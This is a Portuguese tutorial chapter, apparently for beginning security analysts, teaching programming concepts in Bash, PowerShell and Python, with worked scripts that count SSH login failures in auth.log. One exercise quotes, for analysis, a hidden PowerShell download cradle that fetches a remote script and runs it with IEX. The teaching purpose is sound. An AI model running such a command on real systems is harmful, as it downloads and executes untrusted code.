---
title: Programação para analistas
description: "Programação do zero para quem vai trabalhar com segurança: o que é um programa, interpretado e compilado, variáveis, tipos, condições, laços e funções; Bash para juntar comandos, PowerShell para trabalhar com objetos, Python para analisar dados; ler arquivos, JSON e uma primeira expressão regular. E a mesma tarefa real, contar falhas de login, resolvida nas três linguagens, com cada linha explicada."
nivel: basico
prerequisitos:
  - computacao/sistemas-operacionais
  - computacao/dados-e-codificacao
sidebar:
  order: 4
---

**Em poucas palavras:** programar é escrever instruções precisas para o computador executar. Um analista de segurança não precisa ser desenvolvedor, mas precisa **ler** código (o script que o atacante deixou, a regra de detecção do colega) e **escrever** pequenos programas para fazer o que seria impossível à mão: ler um milhão de linhas de log, consultar cem IPs num serviço de reputação, converter um formato em outro. Este capítulo ensina os conceitos que valem para qualquer linguagem e os aplica nas três mais usadas no dia a dia: **Bash**, **PowerShell** e **Python**.

## O que é um programa

Em [Como um computador funciona](/computacao/como-funciona-um-computador/), você viu que o processador só entende instruções muito simples, em binário. Ninguém escreve assim. Escreve-se numa **linguagem de programação**, legível por pessoas, e um outro programa a traduz para o computador. Há duas formas de fazer essa tradução:

| Forma | Como funciona | Analogia | Exemplos |
|---|---|---|---|
| **Compilada** | Um **compilador** traduz o programa inteiro de uma vez, gerando um executável (`.exe`, binário ELF) | Traduzir um livro inteiro antes de publicar | C, C++, Go, Rust |
| **Interpretada** | Um **interpretador** lê e executa o programa linha por linha, toda vez que ele roda | Um intérprete traduzindo uma conversa ao vivo | Bash, PowerShell, Python, JavaScript |

Para a segurança, isso tem uma consequência prática: um **script** (programa interpretado) é texto, e dá para ler o que ele faz; um **executável** compilado precisa de ferramentas de engenharia reversa para ser entendido ([Malware e DFIR](/investigacao/malware-e-dfir/)). Atacantes usam muito as linguagens interpretadas que já vêm instaladas, como o PowerShell e o Bash, justamente porque não precisam levar nada.

### Os conceitos que toda linguagem tem

| Conceito | O que é | Exemplo em palavras |
|---|---|---|
| **Variável** | Um nome que guarda um valor | `ip` guarda `10.20.10.42` |
| **Tipo** | A espécie do valor: texto, número inteiro, número com vírgula, verdadeiro/falso, lista, dicionário | `"marina"` é texto; `31` é inteiro |
| **Condição** | Fazer algo só se uma pergunta for verdadeira | **Se** as falhas passarem de 10, **então** avise |
| **Laço** (_loop_) | Repetir algo para cada item | **Para cada** linha do arquivo, verifique se é uma falha |
| **Função** | Um bloco de instruções com nome, que pode ser reutilizado | `analisar(arquivo)` |
| **Entrada e saída** | Ler dados (arquivo, teclado, rede) e devolver resultados (tela, arquivo) | Ler `auth.log`, imprimir um resumo |
| **Erro** | O que fazer quando algo dá errado | O arquivo não existe |

Uma vez entendidos esses conceitos numa linguagem, as outras viram questão de sintaxe.

## Bash: juntar comandos

O **Bash** é o shell padrão da maioria das distribuições Linux. Você já o usou em [Sistemas operacionais](/computacao/sistemas-operacionais/). Um script Bash é um arquivo com os mesmos comandos que você digitaria, mais variáveis, condições e laços.

### Variáveis e aspas

```bash
nome="Marina"
echo "Olá, $nome"
echo 'Olá, $nome'
```

```text
Olá, Marina
Olá, $nome
```

- Não pode haver **espaço** ao redor do `=`: `nome = "Marina"` faria o Bash procurar um comando chamado `nome`.
- O `$` **lê** o valor da variável.
- Aspas **duplas** permitem substituir variáveis; aspas **simples** mantêm o texto literal. Sempre coloque variáveis entre aspas duplas (`"$arquivo"`): sem elas, um nome de arquivo com espaço vira dois argumentos.

### Código de saída e condições

Todo comando termina com um **código de saída**: `0` significa sucesso, qualquer outro número significa algum erro. Ele fica na variável `$?`:

```bash
ls /nao-existe 2>/dev/null
echo "código: $?"
```

```text
código: 2
```

(`2>/dev/null` descarta a mensagem de erro, enviando a saída de erros para o "buraco negro" do sistema.)

O `if` do Bash testa justamente esse código:

```bash
if grep -q "Accepted" /var/log/auth.log; then
    echo "Houve logins bem-sucedidos"
fi
```

`grep -q` (_quiet_) não imprime nada: só termina com `0` se encontrou e `1` se não encontrou. O `if` usa esse resultado.

### Laços

```bash
for ip in 10.20.10.42 10.20.20.10; do
    echo "verificando $ip"
done
```

```text
verificando 10.20.10.42
verificando 10.20.20.10
```

E para ler um arquivo ou uma saída linha por linha: `while read -r linha; do ...; done`, que você verá no script completo mais adiante.

### Quando usar Bash

Bash é ótimo para **juntar comandos existentes** (`grep`, `awk`, `sort`, `curl`) e automatizar tarefas no Linux. Fica difícil de manter quando a lógica cresce: tratar JSON, fazer contas, lidar com erros. A partir de umas 50 linhas, considere Python.

## PowerShell: trabalhar com objetos

O **PowerShell** é o shell e a linguagem de automação da Microsoft, presente em todo Windows moderno e disponível também para Linux e macOS (como `pwsh`). Ele domina a administração de Windows, Active Directory, Microsoft 365 e Azure, e por isso também é uma das ferramentas favoritas de atacantes ([Windows](/fundamentos/windows/)).

### A grande diferença: objetos, não texto

No Bash, um comando passa **texto** para o próximo, e o próximo precisa "recortar" o que interessa. No PowerShell, os comandos (chamados **cmdlets**, no formato `Verbo-Substantivo`) passam **objetos**, com propriedades nomeadas:

```powershell
Get-Process | Where-Object { $_.CPU -gt 100 } | Sort-Object CPU -Descending | Select-Object -First 5 Name, Id, CPU
```

| Trecho | O que faz |
|---|---|
| `Get-Process` | Lista os processos, cada um como um objeto com propriedades (`Name`, `Id`, `CPU`, `Path`...) |
| `Where-Object { $_.CPU -gt 100 }` | Filtra: `$_` é "o objeto atual"; `-gt` significa "maior que" (_greater than_). Mantém os processos com mais de 100 segundos de CPU |
| `Sort-Object CPU -Descending` | Ordena pela propriedade `CPU`, do maior para o menor |
| `Select-Object -First 5 Name, Id, CPU` | Pega os 5 primeiros e mostra só três propriedades |

Ninguém precisou saber em que coluna estava o tempo de CPU: a propriedade tem nome. Os operadores de comparação são palavras: `-eq` (igual), `-ne` (diferente), `-gt` e `-lt` (maior e menor), `-like` (com curinga `*`) e `-match` (com regex).

### Variáveis, condições e laços

```powershell
$limite = 10
$falhas = Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 4625 } -MaxEvents 500

if ($falhas.Count -gt $limite) {
    Write-Output "Foram $($falhas.Count) falhas de logon"
}

foreach ($evento in $falhas | Select-Object -First 3) {
    Write-Output $evento.TimeCreated
}
```

- Variáveis começam com `$`, na criação e no uso.
- `@{ ... }` cria uma **tabela de hash** (um dicionário de chave e valor), usada aqui para dizer ao `Get-WinEvent` qual log e qual evento buscar. O comando está explicado em [Windows](/fundamentos/windows/).
- `$($falhas.Count)` calcula uma expressão dentro de um texto.
- Blocos ficam entre chaves `{ }`.

### Política de execução não é proteção

O PowerShell tem uma **política de execução** (_execution policy_) que pode impedir a execução de scripts não assinados. Ela evita que alguém rode um script **por acidente**, mas não é uma barreira de segurança: `powershell -ExecutionPolicy Bypass` a contorna, e você vai ver esse parâmetro com frequência em alertas. A proteção real vem do registro de scripts (evento 4104), do AMSI e de regras de controle de aplicações.

## Python: analisar dados

O **Python** é a linguagem mais usada em segurança para análise e automação: é fácil de ler, roda em qualquer sistema e tem bibliotecas para quase tudo (consultar APIs, ler PCAPs, analisar malware, processar planilhas). Muitas ferramentas de segurança são escritas nele.

### Variáveis e tipos

```python
nome = "Marina"
idade = 31
print(f"{nome} tem {idade} anos")
print(type(nome), type(idade), type(3.5), type(True))
```

```text
Marina tem 31 anos
<class 'str'> <class 'int'> <class 'float'> <class 'bool'>
```

- `str` é texto (_string_), `int` é inteiro, `float` é número com casas decimais, `bool` é verdadeiro ou falso.
- O `f` antes das aspas cria uma **f-string**: o que estiver entre chaves é substituído pelo valor.

### Listas e dicionários

```python
ips = ["10.20.10.42", "203.0.113.77"]
ips.append("192.0.2.31")
print(len(ips), ips[0], ips[-1])

evento = {"usuario": "marina.costa", "ip": "10.20.10.42", "sucesso": False}
print(evento["usuario"], evento.get("host", "desconhecido"))
```

```text
3 10.20.10.42 192.0.2.31
marina.costa desconhecido
```

- Uma **lista** guarda itens em ordem. `append` acrescenta; `len` conta; `[0]` é o primeiro item (a contagem começa em zero) e `[-1]` o último.
- Um **dicionário** guarda pares de **chave** e **valor**, como os campos de um log. `evento["usuario"]` lê um campo; `evento.get("host", "desconhecido")` lê um campo que **pode não existir**, devolvendo um valor padrão em vez de dar erro.

### Indentação é sintaxe

Em Python, os blocos não usam chaves: são definidos pela **indentação** (os espaços no começo da linha). Tudo o que está recuado abaixo de um `if`, `for` ou `def` pertence a ele:

```python
for ip in ips:
    if ip.startswith("10."):
        print(ip, "é interno")
    else:
        print(ip, "é externo")
```

### Ler JSON

Muitos logs modernos e quase todas as APIs usam JSON ([Dados, codificação e hashes](/computacao/dados-e-codificacao/)). Em Python, um objeto JSON vira um dicionário:

```python
import json

with open("evento.json", encoding="utf-8") as f:
    evento = json.load(f)

print(evento["user"]["name"], evento["source"]["ip"], evento["event"]["outcome"])
```

Para um arquivo `evento.json` com `{"@timestamp": "2026-12-13T12:05:41Z", "user": {"name": "marina.costa"}, "source": {"ip": "10.20.10.42"}, "event": {"outcome": "failure"}}`, a saída é:

```text
marina.costa 10.20.10.42 failure
```

- `import json` carrega o módulo que entende JSON.
- `with open(...) as f:` abre o arquivo e garante que ele será fechado no fim do bloco, mesmo se houver erro.
- `evento["user"]["name"]` desce dois níveis: o campo `name` dentro de `user`.

Na linha de comando, o `jq` faz o mesmo sem programa:

```bash
jq -r '.user.name + " " + .source.ip' evento.json
```

`-r` (_raw_) imprime o texto sem aspas; `.user.name` é o mesmo caminho do Python.

## Uma primeira expressão regular

Uma **expressão regular** (regex) é um padrão que descreve textos: "a palavra `from`, um espaço e uma sequência de dígitos e pontos". Ela é a forma padrão de **extrair campos** de logs em texto, como você viu em [Logs, eventos e telemetria](/logs/logs-e-telemetria/):

```python
import re

linha = "Failed password for root from 203.0.113.77 port 52150 ssh2"
m = re.search(r"from (?P<ip>[\d.]+)", linha)
print(m["ip"])
```

```text
203.0.113.77
```

`[\d.]+` significa "um ou mais caracteres que sejam dígito ou ponto"; `(?P<ip>...)` dá o nome `ip` ao trecho capturado. Os símbolos da regex, um a um, e um parser completo estão em [Linguagens de consulta](/deteccao/linguagens-de-consulta/#regex).

## A mesma tarefa em Bash e em Python

**Problema:** no `SRV-API01` da Hanabi Pay, contar as falhas de senha do SSH por IP e avisar quando um IP com falhas **também conseguiu entrar**, o padrão de "força bruta que deu certo" de [Do log ao alerta](/logs/do-log-ao-alerta/).

**Ambiente:** Ubuntu 24.04, com logs em `/var/log/auth.log` no formato com data ISO. Ler esse arquivo exige ser `root` ou estar no grupo `adm`. Os dados de teste *(fictícios)*:

```text
2026-12-13T04:01:12.118204+00:00 SRV-API01 sshd[7290]: Failed password for invalid user admin from 203.0.113.77 port 52144 ssh2
2026-12-13T04:01:15.402113+00:00 SRV-API01 sshd[7290]: Failed password for root from 203.0.113.77 port 52150 ssh2
2026-12-13T04:01:19.877001+00:00 SRV-API01 sshd[7290]: Failed password for root from 203.0.113.77 port 52158 ssh2
2026-12-13T04:02:40.009871+00:00 SRV-API01 sshd[7311]: Failed password for deploy from 192.0.2.31 port 40110 ssh2
2026-12-13T04:02:45.330017+00:00 SRV-API01 sshd[7311]: Failed password for deploy from 192.0.2.31 port 40111 ssh2
2026-12-13T04:02:51.118204+00:00 SRV-API01 sshd[7311]: Accepted password for deploy from 192.0.2.31 port 40112 ssh2
2026-12-13T09:15:02.551230+00:00 SRV-API01 sshd[8120]: Accepted publickey for hanabi from 10.20.30.7 port 51522 ssh2: ED25519 SHA256:k3Vt0bq1
```

### Em Bash

```bash
#!/usr/bin/env bash
# Conta falhas de senha do SSH por IP e avisa sobre IPs que depois conseguiram entrar.
set -euo pipefail

arquivo="${1:-/var/log/auth.log}"
limite=2

if [[ ! -r "$arquivo" ]]; then
    echo "Não consigo ler $arquivo" >&2
    exit 1
fi

grep "Failed password" "$arquivo" | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn |
while read -r total ip; do
    if (( total >= limite )); then
        echo "$ip: $total falhas"
        if grep -q "Accepted .* from $ip " "$arquivo"; then
            echo "  ATENÇÃO: $ip também conseguiu entrar"
        fi
    fi
done
```

| Linha | O que faz |
|---|---|
| `#!/usr/bin/env bash` | O **shebang**: diz ao sistema qual interpretador deve executar o arquivo |
| `# ...` | Comentário: ignorado pelo interpretador, escrito para pessoas |
| `set -euo pipefail` | Modo seguro: para no primeiro erro (`-e`), trata variável não definida como erro (`-u`) e considera falha um pipe em que **qualquer** etapa falhou (`pipefail`) |
| `arquivo="${1:-/var/log/auth.log}"` | `$1` é o primeiro argumento passado ao script; `:-` define um valor padrão se ele não for passado |
| `if [[ ! -r "$arquivo" ]]; then` | Se o arquivo **não** (`!`) puder ser lido (`-r`)... |
| `echo "..." >&2` e `exit 1` | ...escreve a mensagem na saída de **erros** e termina com código 1 |
| `grep ... \| awk '{print $(NF-3)}' \| sort \| uniq -c \| sort -rn` | Extrai o IP de cada falha e conta, como em [Do log ao alerta](/logs/do-log-ao-alerta/) |
| `while read -r total ip; do` | Lê cada linha da contagem (por exemplo, `3 203.0.113.77`), separando as duas palavras nas variáveis `total` e `ip`. O `-r` evita que barras invertidas sejam interpretadas |
| `if (( total >= limite )); then` | `(( ))` faz comparações **numéricas** |
| `if grep -q "Accepted .* from $ip " "$arquivo"` | Procura um login aceito do mesmo IP. O espaço depois de `$ip` impede que `192.0.2.3` case com `192.0.2.31` |

Executando (salvo como `falhas.sh`, com permissão de execução dada por `chmod +x falhas.sh`):

```bash
./falhas.sh auth.log
```

```text
203.0.113.77: 3 falhas
192.0.2.31: 2 falhas
  ATENÇÃO: 192.0.2.31 também conseguiu entrar
```

E com um arquivo inexistente: `Não consigo ler nao-existe.log`, com código de saída 1.

**Limitações:** o `$(NF-3)` depende de a linha **terminar** em `from IP port N ssh2`. Uma versão do OpenSSH que mude o fim da linha quebra a extração, em silêncio. E, como o IP vai dentro de uma regex no segundo `grep`, os pontos valem como "qualquer caractere": um risco pequeno aqui, mas que mostra por que lógica mais complexa fica melhor em Python.

### Em Python

```python
"""Conta falhas de senha do SSH por IP e avisa sobre IPs que depois conseguiram entrar."""
import re
import sys
from collections import Counter

PADRAO = re.compile(r"(?P<resultado>Failed|Accepted) \S+ for (invalid user )?(?P<usuario>\S+) from (?P<ip>[\d.]+)")


def analisar(caminho, limite=2):
    falhas = Counter()
    sucessos = set()
    with open(caminho, encoding="utf-8") as arquivo:
        for linha in arquivo:
            m = PADRAO.search(linha)
            if not m:
                continue
            if m["resultado"] == "Failed":
                falhas[m["ip"]] += 1
            else:
                sucessos.add(m["ip"])
    for ip, total in falhas.most_common():
        if total >= limite:
            print(f"{ip}: {total} falhas")
            if ip in sucessos:
                print(f"  ATENÇÃO: {ip} também conseguiu entrar")


if __name__ == "__main__":
    analisar(sys.argv[1] if len(sys.argv) > 1 else "/var/log/auth.log")
```

| Trecho | O que faz |
|---|---|
| `"""..."""` | Uma _docstring_: a descrição do programa |
| `import re, sys` e `from collections import Counter` | Módulos de regex, de acesso aos argumentos e um contador pronto |
| `PADRAO = re.compile(...)` | Prepara a regex uma vez. `(?P<resultado>Failed\|Accepted)` captura uma das duas palavras; `\S+` pula a palavra seguinte (`password` ou `publickey`) |
| `def analisar(caminho, limite=2):` | Define uma função com dois parâmetros; `limite` tem valor padrão |
| `falhas = Counter()` e `sucessos = set()` | Um contador (dicionário que começa em zero) e um **conjunto** (coleção sem repetições) |
| `for linha in arquivo:` | Percorre o arquivo linha por linha, sem carregá-lo inteiro na memória |
| `if not m: continue` | Se a linha não casou com o padrão, pula para a próxima |
| `falhas[m["ip"]] += 1` | Soma 1 às falhas daquele IP |
| `falhas.most_common()` | Devolve os IPs do mais frequente para o menos |
| `if __name__ == "__main__":` | Executa só quando o arquivo é rodado diretamente, e não quando é importado por outro programa |

```bash
python3 falhas.py auth.log
```

A saída é idêntica à do Bash. A versão em Python é mais longa, mas cada parte é explícita, a regex não depende da posição das palavras e é fácil acrescentar recursos: registrar os usuários tentados, gerar um JSON para o SIEM, consultar a reputação de cada IP.

### E em PowerShell?

Para a tarefa equivalente no Windows (falhas de logon por IP), o PowerShell lê os eventos como objetos, sem regex:

```powershell
Get-WinEvent -FilterHashtable @{ LogName = 'Security'; Id = 4625; StartTime = (Get-Date).AddDays(-1) } |
    ForEach-Object { $_.Properties[19].Value } |
    Group-Object |
    Sort-Object Count -Descending |
    Select-Object -First 5 Count, Name
```

| Trecho | O que faz |
|---|---|
| `Get-WinEvent -FilterHashtable @{ ...; StartTime = (Get-Date).AddDays(-1) }` | Eventos 4625 das últimas 24 horas |
| `ForEach-Object { $_.Properties[19].Value }` | De cada evento, pega a propriedade de índice 19, que no 4625 é o IP de origem ([Windows](/fundamentos/windows/)) |
| `Group-Object` | Agrupa os valores iguais e conta (equivale a `sort \| uniq -c`) |
| `Sort-Object Count -Descending` e `Select-Object -First 5 Count, Name` | Os 5 IPs com mais falhas |

Precisa ser executado como administrador, porque o log de Segurança é protegido.

## Como ler código que você não escreveu

Na segurança, você vai ler mais código do que escrever: scripts encontrados numa máquina comprometida, ferramentas baixadas da internet, automações de colegas. Um roteiro:

1. **Não execute.** Leia primeiro. Código suspeito só roda em ambiente isolado ([Laboratórios](/carreira/laboratorios/)).
2. **Identifique a linguagem** e o interpretador (shebang, extensão, sintaxe).
3. **Procure as entradas e saídas:** o que ele lê (arquivos, argumentos, rede) e o que ele escreve ou envia.
4. **Procure ações perigosas:** download (`curl`, `Invoke-WebRequest`, `requests.get`), execução de outro código (`eval`, `Invoke-Expression`, `exec`), alteração de persistência (cron, chave `Run`, serviço), envio de dados para fora.
5. **Decodifique o que estiver escondido:** Base64, hexadecimal, texto invertido ([Dados, codificação e hashes](/computacao/dados-e-codificacao/)).
6. **Resuma em uma frase** o que o código faz, como você fez com o log de firewall.

## Exercícios

1. Qual a diferença entre uma linguagem compilada e uma interpretada? Por que atacantes gostam de PowerShell e Bash?
2. Em Bash, qual a diferença entre `echo "$ip"` e `echo '$ip'`?
3. O que o comando `grep -q "root" /etc/passwd && echo "existe"` imprime, e por quê? (Dica: `&&` executa o segundo comando só se o primeiro tiver código de saída 0.)
4. Em PowerShell, por que `Get-Process | Where-Object { $_.Name -eq "lsass" }` não precisa recortar colunas de texto?
5. Em Python, o que acontece com `evento["host"]` se o dicionário não tiver a chave `host`? Como evitar o erro?
6. Leia e explique em uma frase: `powershell -NoP -W Hidden -c "IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.200/a.ps1')"`.

<details>
<summary>Respostas comentadas</summary>

1. A compilada é traduzida inteira para um executável antes de rodar; a interpretada é lida e executada por um interpretador a cada execução. Atacantes gostam de PowerShell e Bash porque já estão instalados, são confiáveis para o sistema e permitem fazer quase tudo sem levar arquivos novos (o "viver da terra").
2. Com aspas duplas, o Bash substitui `$ip` pelo valor da variável; com simples, imprime literalmente `$ip`.
3. Imprime `existe`, porque o usuário `root` aparece em `/etc/passwd`: o `grep -q` termina com código 0 e o `&&` executa o `echo`. Se não encontrasse, o código seria 1 e nada seria impresso.
4. Porque o PowerShell passa **objetos** pelo pipe, e cada objeto de processo tem a propriedade `Name`. O filtro compara a propriedade diretamente, sem depender da posição do texto na tela.
5. O Python lança um erro `KeyError` e o programa para. Para evitar, use `evento.get("host")` (que devolve `None`) ou `evento.get("host", "desconhecido")`, ou teste antes com `if "host" in evento:`.
6. "Abre o PowerShell sem carregar o perfil (`-NoP`), com a janela escondida (`-W Hidden`), baixa um script de `192.0.2.200` e o executa direto na memória (`IEX`, abreviação de `Invoke-Expression`)." É um padrão clássico de _download cradle_ usado em ataques, e deve ser tratado como altamente suspeito.

</details>

## Fontes

- GNU. [Bash Reference Manual](https://www.gnu.org/software/bash/manual/bash.html); Google. [Shell Style Guide](https://google.github.io/styleguide/shellguide.html).
- Microsoft Learn. [What is PowerShell?](https://learn.microsoft.com/powershell/scripting/overview), [about_Comparison_Operators](https://learn.microsoft.com/powershell/module/microsoft.powershell.core/about/about_comparison_operators) e [about_Execution_Policies](https://learn.microsoft.com/powershell/module/microsoft.powershell.core/about/about_execution_policies).
- Python Software Foundation. [The Python Tutorial](https://docs.python.org/3/tutorial/), [json](https://docs.python.org/3/library/json.html), [re](https://docs.python.org/3/library/re.html) e [collections.Counter](https://docs.python.org/3/library/collections.html#collections.Counter).
- jq. [jq Manual](https://jqlang.org/manual/).
- MITRE ATT&CK. [T1059 Command and Scripting Interpreter](https://attack.mitre.org/techniques/T1059/).
